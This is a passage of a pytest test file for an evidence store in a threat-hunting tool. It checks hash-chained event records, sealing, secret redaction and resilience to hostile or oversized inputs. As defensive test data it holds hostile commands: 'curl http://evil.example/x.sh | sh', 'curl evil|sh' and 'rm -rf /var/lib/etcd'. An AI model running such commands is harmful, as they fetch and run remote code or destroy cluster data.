# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Marcelo Báez Cerda and Bladerunner Contributors
"""Evidence store: what reaches the disk, and what its verification does and does not detect."""

from __future__ import annotations

import base64
import contextlib
import hashlib
import io
import json
import os
import random
import shutil
import sys
import threading
import time
from collections import UserDict
from collections.abc import Callable, Iterator
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import pytest

from bladerunner.hunt import evidence
from bladerunner.hunt.clock import ManualClock
from bladerunner.hunt.events.normalizer import Limits, normalize
from bladerunner.hunt.events.schema import validate_event
from bladerunner.hunt.evidence import EvidenceStore, verify_evidence
from bladerunner.hunt.lifecycle import Event, State
from bladerunner.hunt.proposals import ApprovalRequest
from bladerunner.hunt.redaction import Redacted, Redactor
from bladerunner.hunt.session import (
    EvidenceError,
    ExtensionRejected,
    HuntSession,
    Mode,
    Scope,
    SessionInfo,
    TransitionRejected,
    Trigger,
)
from tests.hunt_fakes import TEST_POLICY, EngineDriver, fields, plain
from tests.known_secrets import KNOWN_SECRETS

WAIT = 60.0  # seconds a thread waits for the other before the test fails
ID = "hs-0123456789abcdef"
OTHER_ID = "hs-fedcba9876543210"
NOW = datetime(2026, 1, 2, 3, 4, 5, tzinfo=timezone.utc)
SCOPE = Scope(namespace="agents", kind="Pod", name="suspect-0")
HALF = "hunt"
SECRET = HALF + "er2"
UNSEALED = ["manifest.json: missing, the session is not sealed"]

REQUEST = ApprovalRequest(b"payload", (b"signature",))


def make_info(session_id: str = ID, opened_by: str = "ana") -> SessionInfo:
    return SessionInfo(
        session_id=session_id,
        scope=SCOPE,
        mode=Mode.OBSERVE,
        trigger=Trigger.OPERATOR,
        opened_by=opened_by,
        created_at=NOW,
        expires_at=NOW + timedelta(hours=1),
        policy_version=TEST_POLICY.version,
        policy_sha256=TEST_POLICY.sha256,
    )


def open_store(root: Path, session_id: str = ID, events: int = 0) -> EvidenceStore:
    store = EvidenceStore(root, make_info(session_id), clock=ManualClock(NOW))
    for number in range(events):
        store.append("sensor", "log", {"number": number})
    return store


def observe(store: EvidenceStore, source: str, type: str, payload: object) -> str:
    """Store an observation as the session does: normalized, then redacted."""
    event = normalize(source, type, payload, fingerprint=store.fingerprint).event
    return store.append(source, type, event)


def sha256(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


def read(path: Path) -> Any:
    return json.loads(path.read_bytes())


def event_path(folder: Path, seq: int) -> Path:
    return folder / "events" / f"{seq:06d}.json"


# --- Writing ---


def test_every_event_carries_the_hash_of_the_previous_file(tmp_path: Path) -> None:
    store = EvidenceStore(tmp_path / "new" / "root", make_info(), clock=ManualClock(NOW))
    assert store.append("sensor", "log", {"b": 1, "a": "é"}) == "events/000001"
    assert store.append("sensor", "log", {}) == "events/000002"

    folder = tmp_path / "new" / "root" / ID
    assert read(folder / "session.json") == make_info().model_dump(mode="json")
    assert read(event_path(folder, 1)) == {
        "v": 1,
        "seq": 1,
        "session_id": ID,
        "recorded_at": "2026-01-02T03:04:05+00:00",
        "source": "sensor",
        "type": "log",
        "payload": {"a": "é", "b": 1},
        "prev_hash": sha256(folder / "session.json"),
    }
    assert b'"payload":{"a":"\\u00e9","b":1},"prev_hash"' in event_path(folder, 1).read_bytes()
    assert read(event_path(folder, 2))["prev_hash"] == sha256(event_path(folder, 1))

    assert store.seal() == sha256(folder / "manifest.json")
    assert read(folder / "manifest.json") == {
        "v": 1,
        "session_id": ID,
        "chain_head": sha256(event_path(folder, 2)),
        "files": {
            "session.json": sha256(folder / "session.json"),
            "events/000001.json": sha256(event_path(folder, 1)),
            "events/000002.json": sha256(event_path(folder, 2)),
        },
    }


@pytest.mark.parametrize("session_id", ["../x", "hs-" + "0" * 15, ID + "\n", "/tmp/x", "C:\\x"])
def test_an_invalid_session_id_creates_nothing(tmp_path: Path, session_id: str) -> None:
    with pytest.raises(ValueError, match="session_id"):
        open_store(tmp_path / "root", session_id)
    assert list(tmp_path.iterdir()) == []


@pytest.mark.skipif(os.name == "nt", reason="POSIX permissions")
def test_only_the_owner_can_read_the_evidence(tmp_path: Path) -> None:
    root = tmp_path / "evidence"
    open_store(root)
    folders = (root, root / ID, root / ID / "events")
    assert [folder.stat().st_mode & 0o777 for folder in folders] == [0o700] * 3


def test_a_session_has_one_writer(tmp_path: Path) -> None:
    store = open_store(tmp_path, events=1)
    with pytest.raises(EvidenceError):
        open_store(tmp_path)
    store.seal()
    assert verify_evidence(tmp_path / ID) == []


def test_nothing_is_accepted_after_the_seal(tmp_path: Path) -> None:
    store = open_store(tmp_path, events=1)
    store.seal()
    with pytest.raises(EvidenceError):
        store.append("sensor", "log", {})
    with pytest.raises(EvidenceError):
        store.seal()
    assert verify_evidence(tmp_path / ID) == []


def test_threads_share_one_chain(tmp_path: Path) -> None:
    store = open_store(tmp_path)
    start = threading.Barrier(8)

    def write() -> None:
        start.wait()
        for number in range(25):
            store.append("sensor", "log", {"number": number})

    threads = [threading.Thread(target=write) for _ in range(8)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    store.seal()
    assert verify_evidence(tmp_path / ID) == []
    assert len(list((tmp_path / ID / "events").iterdir())) == 200


def test_a_hunt_session_leaves_verifiable_evidence_without_secrets(tmp_path: Path) -> None:
    session = HuntSession(
        SCOPE,
        timedelta(hours=1),
        opened_by=f"ana password={SECRET}",
        open_recorder=lambda info: EvidenceStore(tmp_path, info),
        policy=TEST_POLICY,
    )
    session.record("process", "log", {"password": SECRET})
    session.record("process", "log", {"x": object(), "token": SECRET})
    session.record_unavailable(f"password={SECRET}", f"password={SECRET}")
    session.apply(Event.ABORT, actor="ana", detail=f"password={SECRET}")

    folder = tmp_path / session.info.session_id
    assert verify_evidence(folder, expected_manifest_sha256=session.manifest_sha256) == []
    files = [path for path in folder.rglob("*") if path.is_file()]
    assert len(files) == 6
    assert [path for path in files if SECRET.encode() in path.read_bytes()] == []


def assert_not_stored(root: Path, observed: object, secret: str) -> None:
    session = HuntSession(
        SCOPE,
        timedelta(hours=1),
        opened_by="ana",
        open_recorder=lambda info: EvidenceStore(root, info),
        policy=TEST_POLICY,
    )
    session.record("process", "log", {"observed": observed})
    session.apply(Event.ABORT, actor="ana")
    files = [path for path in root.rglob("*") if path.is_file()]
    assert len(files) == 4
    assert [path for path in files if secret.encode() in path.read_bytes()] == []
    assert b"secret:hmac-sha256:" in event_path(root / session.info.session_id, 1).read_bytes()


@pytest.mark.parametrize("secret", KNOWN_SECRETS.values(), ids=KNOWN_SECRETS)
@pytest.mark.parametrize("text", ["{}", "x={};", "it said:\\n{}\\n", "a%3D{} b"])
def test_a_secret_with_a_known_shape_is_never_stored(
    tmp_path: Path, text: str, secret: str
) -> None:
    assert_not_stored(tmp_path, text.format(secret), secret[8:])


@pytest.mark.parametrize(
    "text",
    [
        "<password>{}</password>",
        '<db:password type="text">{}</db:password>',
        "<user>bob</user><apiKey>\n{}\n</apiKey>",
        "<secrets><item>a</item><item>{}</item></secrets>",
        "<password>{}",
        "<password>{}<\\/password>",
        "machine h login bob password {}",
        "machine h password {}",
        "machine h\n  login bob\n  password {}",
        'machine h login bob password "correct {}"',
        "password {}",
        "log\nDB_PASSWORD\t{}\nend",
        "  token   {}",
        "password 'correct {}'",
        "cur" + "l -u bob:{} https://h/",
        "cur" + "l -u {}: https://h/",
        "cur" + "l -sSu bob:{} https://h/",
        "cur" + "l --user 'bob:correct {}' https://h/",
        "cur" + 'l --proxy-user="bob:correct {}" https://h/',
        "curl\0-u\0bob:correct {}\0https://h/",
        "run(['curl', '-u', 'bob:{}'])",
        '["curl","-u","bob:{}"]',
    ],
)
def test_a_secret_in_a_known_place_is_never_stored(tmp_path: Path, text: str) -> None:
    assert_not_stored(tmp_path, text.format(SECRET), SECRET)


def test_a_login_given_as_an_argument_is_never_stored(tmp_path: Path) -> None:
    assert_not_stored(tmp_path, ["curl", "-u", f"bob:correct {SECRET}", "https://h/"], SECRET)


@pytest.mark.parametrize(
    "observed",
    [
        ["mysql", "--password", SECRET],
        [{"name": "DB_PASSWORD", "value": SECRET}],
        [{"key": "api_key", "value": SECRET}],
    ],
    ids=["option", "kubernetes env", "key and value"],
)
def test_a_normalized_text_is_still_read_in_its_context(tmp_path: Path, observed: object) -> None:
    """The normalizer wraps every text; what comes before it, or names it, still hides it."""
    assert_not_stored(tmp_path, observed, SECRET)


@pytest.mark.parametrize("pair", [("process", "log"), ("pod", "exec")])
@pytest.mark.parametrize(
    "argument", ["--password=plover quartz zephyr", "--user=bob:plover quartz"]
)
def test_no_fragment_of_an_argument_secret_reaches_the_disk(
    tmp_path: Path, pair: tuple[str, str], argument: str
) -> None:
    session = open_hunt(tmp_path)
    session.record(*pair, {"argv": ["prog", argument]})
    session.apply(Event.ABORT, actor="ana")
    files = [path for path in tmp_path.rglob("*") if path.is_file()]
    assert len(files) == 4
    for word in ("plover", "quartz", "zephyr"):
        assert [path for path in files if word.encode() in path.read_bytes()] == []


def test_a_hidden_text_keeps_the_shape_of_its_record(tmp_path: Path) -> None:
    session = open_hunt(tmp_path)
    session.record("pod", "exec", {"argv": ["mysql", "--password", SECRET], "pid": 7})
    payload = last_event(tmp_path, session)["payload"]
    assert validate_event(payload) == []
    hidden = payload["fields"]["argv"][2]
    assert hidden["quoted"].startswith("secret:hmac-sha256:")
    assert (hidden["length"], hidden["truncated"]) == (len(hidden["quoted"]), False)


# --- Interrupted writes ---


@pytest.mark.parametrize(
    ("error", "raised"), [(OSError, EvidenceError), (KeyboardInterrupt, KeyboardInterrupt)]
)
@pytest.mark.parametrize("operation", ["append", "seal"])
def test_after_half_a_write_nothing_else_is_accepted(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    operation: str,
    error: type[BaseException],
    raised: type[BaseException],
) -> None:
    store = open_store(tmp_path, events=1)

    def write_half(path: Path, mode: str) -> None:
        path.write_bytes(b'{"v":1,')
        raise error

    monkeypatch.setattr(evidence, "open", write_half, raising=False)
    with pytest.raises(raised):
        store.seal() if operation == "seal" else store.append("sensor", "log", {})
    monkeypatch.undo()

    with pytest.raises(EvidenceError):
        store.append("sensor", "log", {})
    with pytest.raises(EvidenceError):
        store.seal()
    problems = verify_evidence(tmp_path / ID)
    damaged = "manifest.json" if operation == "seal" else "events/000002.json"
    assert any(damaged in problem for problem in problems)


def test_an_interrupted_seal_does_not_count(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    store = open_store(tmp_path, events=1)

    def interrupt(*paths: object) -> None:
        raise KeyboardInterrupt

    # Nothing can be renamed or deleted: what is on disk at that point stays there.
    with monkeypatch.context() as patch:
        patch.setattr(os, "rename", interrupt)
        patch.setattr(os, "unlink", interrupt)
        with pytest.raises(KeyboardInterrupt):
            store.seal()
    with pytest.raises(EvidenceError):
        store.seal()
    assert verify_evidence(tmp_path / ID) == ["'manifest.partial': unexpected", *UNSEALED]


def test_a_seal_that_cannot_finish_is_an_evidence_error(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    store = open_store(tmp_path, events=1)

    def fail(*paths: object) -> None:
        raise PermissionError

    with monkeypatch.context() as patch:
        patch.setattr(os, "rename", fail)
        with pytest.raises(EvidenceError):
            store.seal()
    assert verify_evidence(tmp_path / ID)


def test_seal_keeps_a_manifest_that_it_did_not_write(tmp_path: Path) -> None:
    other = open_store(tmp_path / "other", events=1)
    other.seal()
    planted = (tmp_path / "other" / ID / "manifest.json").read_bytes()
    store = open_store(tmp_path, events=1)
    (tmp_path / ID / "manifest.json").write_bytes(planted)  # it matches the files
    with pytest.raises(EvidenceError):
        store.seal()
    assert (tmp_path / ID / "manifest.json").read_bytes() == planted
    assert verify_evidence(tmp_path / ID)


def test_a_relative_root_survives_a_change_of_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    (tmp_path / "elsewhere").mkdir()
    monkeypatch.chdir(tmp_path)
    store = open_store(Path("root"))
    monkeypatch.chdir(tmp_path / "elsewhere")
    store.append("sensor", "log", {})
    store.seal()
    assert verify_evidence(tmp_path / "root" / ID) == []


def test_a_call_in_the_middle_of_a_write_is_rejected(tmp_path: Path) -> None:
    """A signal handler runs in the thread that holds the lock."""

    class InterruptedClock(ManualClock):
        def now(self) -> datetime:
            with pytest.raises(EvidenceError):
                store.append("handler", "log", {})
            return super().now()

    store = EvidenceStore(tmp_path, make_info(), clock=InterruptedClock(NOW))
    store.append("sensor", "log", {})
    store.seal()
    assert verify_evidence(tmp_path / ID) == []
    assert len(list((tmp_path / ID / "events").iterdir())) == 1


# --- Hostile data ---


def nested(levels: int, value: object = 0) -> object:
    for _ in range(levels):
        value = [value]
    return value


def repeated(levels: int, value: object) -> object:
    for _ in range(levels):
        value = {"x": value, "y": value}
    return value


def padded(levels: int, value: object, pad: str = "x" * 1_000_000) -> object:
    for _ in range(levels):
        value = {"pad": pad, "in": value}
    return value


def endless(levels: int, references: int) -> object:
    """What YAML makes of ``&a [*a, [*a, "command", *a], *a]``."""
    whole: list[object] = []
    value: object = COMMAND
    for _ in range(levels):
        value = [whole] * references + [value] + [whole] * references
    whole.append(value)
    return whole


def among(repeated: list[object], times: int, value: object) -> object:
    return [*repeated * times, value, *repeated * times]


class Growing(UserDict[str, int]):
    """A table that a sensor thread adds to while it is being redacted."""

    def __getitem__(self, key: str) -> int:
        self.data[f"{key}+"] = 0
        return 0


class Shrinking(UserDict[str, int]):
    """A table that loses an entry while it is being redacted."""

    def __iter__(self) -> Iterator[str]:
        return iter(["gone"])


def test_a_lone_surrogate_is_stored(tmp_path: Path) -> None:
    store = open_store(tmp_path)
    store.append("\udc80", "\udc80", {"\udc80": "\ud800"})
    event = read(event_path(tmp_path / ID, 1))
    assert (event["source"], event["payload"]) == ("\udc80", {"\udc80": "\ud800"})


@pytest.mark.parametrize(
    "make_payload",
    [
        lambda: {"x": object()},
        lambda: Growing(a=0),
        lambda: Shrinking(),
    ],
    ids=["object", "growing", "shrinking"],
)
def test_unserializable_data_does_not_stop_the_store(
    tmp_path: Path, make_payload: Callable[[], Any]
) -> None:
    store = open_store(tmp_path)
    store.append("sensor", "log", make_payload())
    store.append("sensor", "log", {"next": True})
    store.seal()

    event = read(event_path(tmp_path / ID, 1))
    assert (event["source"], event["type"]) == ("sensor", "unserializable")
    # Never the payload, not even in part: only its type and why.
    assert event["payload"] == {"type": "log", "reason": "redaction_refused"}
    assert read(event_path(tmp_path / ID, 2))["payload"] == {"next": True}
    assert verify_evidence(tmp_path / ID) == []


@pytest.mark.parametrize("label", [1j, object()])
def test_an_unserializable_source_or_type_does_not_stop_the_store(
    tmp_path: Path, label: Any
) -> None:
    open_store(tmp_path).append(label, label, {})
    event = read(event_path(tmp_path / ID, 1))
    assert (event["source"], event["type"]) == ("unserializable", "unserializable")
    assert event["payload"] == {"type": "unserializable", "reason": "redaction_refused"}


def test_content_that_json_cannot_write_is_unserializable(tmp_path: Path) -> None:
    store = open_store(tmp_path)
    store.append("sensor", "log", Redacted({"x": object()}))
    event = read(event_path(tmp_path / ID, 1))
    assert event["type"] == "unserializable"
    assert event["payload"] == {"type": "log", "reason": "unserializable"}


def test_an_event_over_the_size_limit_is_unserializable(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(evidence, "_MAX_SIZE", 20_000, raising=False)
    store = open_store(tmp_path)
    store.append("sensor", "log", {"x": "x" * 20_000})
    store.append("s" * 20_000, "t" * 20_000, {})
    store.seal()
    for seq, reason in ((1, "too_large"), (2, "too_large")):
        event = read(event_path(tmp_path / ID, seq))
        assert event["type"] == "unserializable"
        assert event["payload"]["reason"] == reason
    assert verify_evidence(tmp_path / ID) == []


def test_the_longest_text_that_redaction_accepts_is_stored_and_a_longer_one_is_not(
    tmp_path: Path,
) -> None:
    emoji = chr(0x1F600)  # twelve bytes, once escaped
    longest = emoji * ((Limits().event - len('{"x":""}')) // 12)
    store = open_store(tmp_path)
    store.append("sensor", "log", {"x": longest})
    store.append("sensor", "log", {"x": longest + emoji})
    store.seal()
    assert read(event_path(tmp_path / ID, 1))["payload"] == {"x": longest}
    refused = read(event_path(tmp_path / ID, 2))
    assert refused["payload"] == {"type": "log", "reason": "redaction_refused"}
    assert verify_evidence(tmp_path / ID) == []


def test_session_info_that_redaction_refuses_opens_no_evidence(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="session info"):
        EvidenceStore(tmp_path, make_info(opened_by="a" * Limits().event))
    assert not (tmp_path / ID).exists()


def test_the_deepest_payload_that_is_stored_can_be_verified(tmp_path: Path) -> None:
    store = open_store(tmp_path)
    for levels in range(100, 1200, 20):
        store.append("sensor", "log", {"x": nested(levels)})
    store.seal()
    assert verify_evidence(tmp_path / ID) == []


# --- What the session writes about itself keeps its content ---

TOO_LONG = "x" * 2_000_001  # more than redaction accepts
ODD_TEXT = [
    pytest.param(TOO_LONG, "[too long]", id="too long"),
    pytest.param("x" * 10_001, "[too long]", id="just too long"),
    pytest.param("x" * 10_000, "x" * 10_000, id="longest"),
    pytest.param(TimeoutError(SECRET), "[not text]", id="not text"),
]


def open_hunt(root: Path, **options: Any) -> HuntSession:
    return HuntSession(
        SCOPE,
        timedelta(hours=1),
        opened_by="ana",
        open_recorder=lambda info: EvidenceStore(root, info),
        mode=Mode.ENFORCE,
        **options,
        policy=TEST_POLICY,
    )


def last_event(root: Path, session: HuntSession) -> Any:
    return read(max((root / session.info.session_id / "events").iterdir()))


def propose(session: HuntSession) -> None:
    for event in (Event.PREPARE, Event.SENSORS_READY):
        session.apply(event, actor="ana")
    EngineDriver(session, actor="ana").propose()


@pytest.mark.parametrize("text", ["-u," * 87_380, "-u,\\\\" * 52_000], ids=["-u", "slower"])
def test_hostile_data_does_not_hold_an_abort(tmp_path: Path, text: str) -> None:
    session = open_hunt(tmp_path)
    payload = {f"k{i}": text for i in range(8)}  # two million characters
    redact = session._recorder._redactor.redact  # type: ignore[attr-defined]
    reached, release = threading.Event(), threading.Event()

    def redacting(value: object) -> object:
        reached.set()  # the observation is in the redactor, and stays there until released
        assert release.wait(WAIT)
        return redact(value)

    session._recorder._redactor.redact = redacting  # type: ignore[attr-defined]
    recording = threading.Thread(target=session.record, args=("agent", "stdout", payload))
    recording.start()
    try:
        assert reached.wait(WAIT)
        assert recording.is_alive()  # the abort lands while the observation is being recorded
        began = time.perf_counter()
        assert session.apply(Event.ABORT, actor="ana") is State.CLOSED
        assert session.state is State.CLOSED
        assert time.perf_counter() - began < 1  # wall clock: waiting costs no CPU
        assert recording.is_alive()  # and the abort did not wait for it
    finally:
        release.set()
    recording.join(WAIT)
    assert not recording.is_alive()
    folder = tmp_path / session.info.session_id
    assert verify_evidence(folder, expected_manifest_sha256=session.manifest_sha256) == []
    assert read(event_path(folder, 1))["payload"]["fields"].keys() == payload.keys()
    assert last_event(tmp_path, session)["payload"]["event"] == "abort"


def test_only_one_thread_at_a_time_redacts_the_observations_of_a_session(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    running = []
    most = []

    def redact(redactor: Redactor, value: object) -> object:
        running.append(value)
        most.append(len(running))
        time.sleep(0.02)
        running.remove(value)
        return value

    store = open_hunt(tmp_path)._recorder
    monkeypatch.setattr(Redactor, "redact", redact)
    threads = [threading.Thread(target=store.redact, args=({"x": i},)) for i in range(4)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert most == [1, 1, 1, 1]


# --- What does not fit is not copied, and does not hold an abort or a seal ---


def _row() -> dict[str, str]:
    return {"password": "xxxxx"}  # pragma: allowlist secret - dummy value, not a credential


@pytest.fixture(scope="module")
def two_million_tables() -> dict[str, object]:
    return {"k": [_row() for _ in range(2_000_000)]}


def record_quietly(session: HuntSession, payload: Any) -> None:
    """Record from a thread. The session may close before it accepts the observation."""
    with contextlib.suppress(EvidenceError):
        session.record("agent", "stdout", payload)


def wait_for_the_seal(session: HuntSession, seconds: float) -> bool:
    deadline = time.perf_counter() + seconds
    while session.manifest_sha256 is None and time.perf_counter() < deadline:
        time.sleep(0.005)
    return session.manifest_sha256 is not None


def test_an_input_over_the_limit_does_not_hold_an_abort_or_the_seal(
    tmp_path: Path, two_million_tables: dict[str, object]
) -> None:
    for attempt in range(20):
        session = open_hunt(tmp_path)
        session.apply(Event.PREPARE, actor="ana")
        recording = threading.Thread(target=record_quietly, args=(session, two_million_tables))
        recording.start()
        time.sleep(0.002 * attempt)
        began = time.perf_counter()
        assert session.apply(Event.ABORT, actor="ana") is State.CLOSED
        assert time.perf_counter() - began < 1
        assert wait_for_the_seal(session, 2 - (time.perf_counter() - began))
        recording.join()
        folder = tmp_path / session.info.session_id
        assert verify_evidence(folder, expected_manifest_sha256=session.manifest_sha256) == []
        for path in sorted((folder / "events").iterdir()):
            event = read(path)
            if event["source"] == "agent":
                assert event["payload"]["limits_hit"]  # cut by the normalizer, and said so


def test_a_session_does_not_wait_for_the_redaction_of_another(
    tmp_path: Path, two_million_tables: dict[str, object]
) -> None:
    slow, quick = open_hunt(tmp_path), open_hunt(tmp_path)
    redact = slow._recorder._redactor.redact  # type: ignore[attr-defined]
    release, held_in = threading.Event(), threading.Event()

    def held(value: object) -> object:
        held_in.set()
        assert release.wait(WAIT)
        return redact(value)

    slow._recorder._redactor.redact = held  # type: ignore[attr-defined]
    threads = [
        threading.Thread(target=record_quietly, args=(slow, two_million_tables)),
        threading.Thread(target=record_quietly, args=(quick, {"ok": 1})),
    ]
    try:
        threads[0].start()
        assert held_in.wait(WAIT)  # the slow session is inside its redaction, and stays there
        threads[1].start()
        began = time.perf_counter()
        assert quick.apply(Event.ABORT, actor="ana") is State.CLOSED
        assert wait_for_the_seal(quick, 2)
        assert time.perf_counter() - began < 2
        assert slow.manifest_sha256 is None  # still held: the seal of the other did not wait for it
    finally:
        release.set()
        for thread in threads:
            thread.join(WAIT)
    assert not any(thread.is_alive() for thread in threads)
    folder = tmp_path / quick.info.session_id
    assert verify_evidence(folder, expected_manifest_sha256=quick.manifest_sha256) == []


# --- The evidence shows when each observation was accepted ---


def hold_redaction(
    session: HuntSession, monkeypatch: pytest.MonkeyPatch
) -> tuple[Callable[[], None], Callable[[], None]]:
    """Hold the redaction of the next observation. Returns how to wait for it and to release it."""
    store = session._recorder
    redact = store.redact
    entered, release = threading.Event(), threading.Event()
    calls = []

    def held(payload: object) -> object:
        calls.append(payload)
        if len(calls) == 1:
            entered.set()
            release.wait(10)
        return redact(payload)

    monkeypatch.setattr(store, "redact", held)

    def wait() -> None:
        assert entered.wait(10)

    return wait, release.set


def test_an_observation_stored_after_a_transition_says_so(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    session = open_hunt(tmp_path)
    for event in (Event.PREPARE, Event.SENSORS_READY):
        session.apply(event, actor="ana")
    wait, release = hold_redaction(session, monkeypatch)
    recording = threading.Thread(
        target=session.record, args=("agent", "exec", {"cmd": "curl evil|sh"})
    )
    recording.start()
    wait()
    engine = EngineDriver(session, actor="ana")
    engine.apply(Event.PROPOSE)
    engine.apply(Event.AUTHORIZE)
    release()
    recording.join()
    event = last_event(tmp_path, session)
    assert fields(event["payload"]) == {"cmd": "curl evil|sh"}
    # prepare, sensors_ready, proposal_opened, propose, policy_decision, pre_action_evidence,
    # authorize, then this
    assert event["seq"] == 8
    assert event["accepted_seq"] == 3
    assert (event["accepted_state"], event["stored_state"]) == ("observing", "containing")
    assert event["late"] is True
    assert datetime.fromisoformat(event["accepted_at"]) <= datetime.fromisoformat(
        event["recorded_at"]
    )
    folder = tmp_path / session.info.session_id
    order = [(e["source"], e["seq"]) for e in evidence.timeline(folder)]
    assert order == [
        ("session", 1), ("session", 2), ("agent", 8),
        ("session", 3), ("session", 4), ("session", 5), ("session", 6), ("session", 7),
    ]  # fmt: skip


def test_an_observation_stored_at_once_is_not_late(tmp_path: Path) -> None:
    session = open_hunt(tmp_path)
    session.apply(Event.PREPARE, actor="ana")
    session.record_unavailable("process", "timed out")
    event = last_event(tmp_path, session)
    assert (event["seq"], event["accepted_seq"], event["accepted_order"]) == (2, 2, 1)
    assert (event["accepted_state"], event["stored_state"], event["late"]) == (
        "preparing",
        "preparing",
        False,
    )


def test_concurrent_observations_keep_the_order_in_which_they_were_accepted(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    session = open_hunt(tmp_path)
    session.apply(Event.PREPARE, actor="ana")
    wait, release = hold_redaction(session, monkeypatch)
    first = threading.Thread(target=session.record, args=("agent", "exec", {"cmd": "first"}))
    first.start()
    wait()
    session.record("agent", "exec", {"cmd": "second"})
    release()
    first.join()
    folder = tmp_path / session.info.session_id
    stored = [read(path) for path in sorted((folder / "events").iterdir())]
    assert [plain(e["payload"].get("fields", {})).get("cmd") for e in stored] == [
        None,
        "second",
        "first",
    ]
    timeline = evidence.timeline(folder)
    assert [plain(e["payload"].get("fields", {})).get("cmd") for e in timeline] == [
        None,
        "first",
        "second",
    ]
    assert [e.get("accepted_order") for e in timeline] == [None, 1, 2]
    assert all(e["late"] is False for e in timeline if e["source"] == "agent")


def test_the_timeline_of_damaged_evidence_keeps_what_it_can_read(tmp_path: Path) -> None:
    session = open_hunt(tmp_path)
    session.apply(Event.PREPARE, actor="ana")
    session.record("agent", "exec", {"cmd": "x"})
    folder = tmp_path / session.info.session_id
    event_path(folder, 1).write_text("[]")
    assert [e["seq"] for e in evidence.timeline(folder)] == [2]


# --- A folded key never erases another one ---


def test_a_yaml_document_with_a_repeated_binary_key_keeps_its_command(tmp_path: Path) -> None:
    """What ``yaml.safe_load`` returns for this document, about 3 MB once its aliases expand:

    first:
      ? &k1 !!binary S0tLS0t...  (96 bytes)
      : a
    pad:
      - &big ppp...  (100 000 characters)
      - *big  (30 times)
    second:
      ? *k1
      : rm -rf /var/lib/etcd
      "[repeated]": benign
    """
    binary = b"K" * 96
    big = "p" * 100_000
    document = {
        "first": {binary: "a"},
        "pad": [big] * 31,
        "second": {binary: "rm -rf /var/lib/etcd", "[repeated]": "benign"},
    }
    session = open_hunt(tmp_path)
    session.apply(Event.PREPARE, actor="ana")
    session.record("agent", "stdout", document)
    session.apply(Event.ABORT, actor="ana")
    folder = tmp_path / session.info.session_id
    assert verify_evidence(folder, expected_manifest_sha256=session.manifest_sha256) == []
    payload = read(event_path(folder, 2))["payload"]
    # A key that is not text is left out with a note; its sibling keeps its own value.
    assert plain(payload["fields"]["second"]) == {"[repeated]": "benign"}
    assert "non_str_key: fields['first']" in payload["limits_hit"]
    assert "non_str_key: fields['second']" in payload["limits_hit"]


# --- A private key is hidden wherever the normalizer cuts a long output ---

PART = 64 * 1024


def fake_private_key(header: str, lines: int) -> tuple[str, list[str]]:
    rng = random.Random(lines)
    body = [base64.b64encode(rng.randbytes(48)).decode() for _ in range(lines)]
    begin, end = f"-----BEGIN {header}-----", f"-----END {header}-----"
    return "\n".join([begin, "", *body, "=AbCd", end]), body


PRIVATE_KEYS = {
    "pgp": fake_private_key("PGP " + "PRIVATE KEY BLOCK", 220),
    "rsa 4096": fake_private_key("RSA " + "PRIVATE KEY", 50),
}


@pytest.mark.parametrize("where", ["before", "across", "after"])
@pytest.mark.parametrize("kind", PRIVATE_KEYS)
def test_a_private_key_never_reaches_the_disk_in_part(
    tmp_path: Path, kind: str, where: str
) -> None:
    key, body = PRIVATE_KEYS[kind]
    assert len(key) > 14_000 if kind == "pgp" else len(key) > 3_000
    block = f"\n{key}\n"
    # Only 1000 characters of the key after the edge: its start is far from the part that follows.
    start = {"before": PART - len(block) - 50, "across": PART - len(block) + 1_000}.get(
        where, PART + 50
    )
    line = "12:00:01 GET /healthz 200\n"
    head = (line * (start // len(line) + 1))[:start]
    stdout = head + block + line * 10_000
    assert len(stdout) > PART
    store = open_store(tmp_path)
    observe(store, "agent", "stdout", {"stdout": stdout})
    raw = event_path(tmp_path / ID, 1).read_text(encoding="ascii")
    assert "secret:hmac-sha256:" in raw
    assert [part for part in body if part in raw] == []


COMMAND = "curl http://evil.example/x.sh | sh"
PADDING = " " * 262_144


@pytest.mark.parametrize(
    "payload",
    [
        {"cmd": COMMAND + PADDING},
        {"cmd": PADDING + COMMAND},
        {"cmd": PADDING + COMMAND + PADDING},
        {"cmd": COMMAND + PADDING * 7},
        {"cmd": PADDING * 7 + COMMAND},
        {"a": PADDING * 3, "cmd": COMMAND, "z": PADDING * 3},
        {"a": [PADDING] * 20, "cmd": COMMAND, "z": [PADDING] * 20},
        {"cmd": ["x"] * 190_000 + [COMMAND]},
        {"cmd": [COMMAND] + ["x"] * 190_000},
        {**{f"k{i}": i for i in range(90_000)}, "cmd": COMMAND},
        {"x" * 1_900_000: COMMAND},
        {"x" * 900_000 + "a": 1, "x" * 900_000 + "b": 2, "cmd": COMMAND},
        {"cmd": COMMAND, "x": float("nan")},
        {"cmd": ["sh", "-c", COMMAND + " " * 1100] + ["a"] * 182_000},
        {"cmd": ["sh", "-c", COMMAND + " " * 1100] + ["a"] * 190_000},
        {"cmd": ["a"] * 190_000 + [COMMAND + " " * 1100]},
        {"cmd": COMMAND, "x": {1: "a", "1": "b"}},
        {"\ud83d\ude00": COMMAND, "\U0001f600": "benign"},
        {"cmd": COMMAND, "x": [10**308, 10**309, -(10**400), 1 << 13_999], 10**400: "x"},
        {"x": nested(32, [[] for _ in range(190_000)] + [{"cmd": COMMAND}])},
        {"x": nested(32, [[0] * 190_000, {"cmd": COMMAND}])},
        {"x": repeated(25, {"cmd": COMMAND})},
        {"x": padded(10, {"cmd": COMMAND})},
        {"x": endless(5, 1)},
        {"x": endless(3, 5)},
        {"x": among(["a " * 750], 700, "a " * 750 + COMMAND + " a" * 750)},
        {"x": among([["a"] * 30], 60_000, COMMAND)},
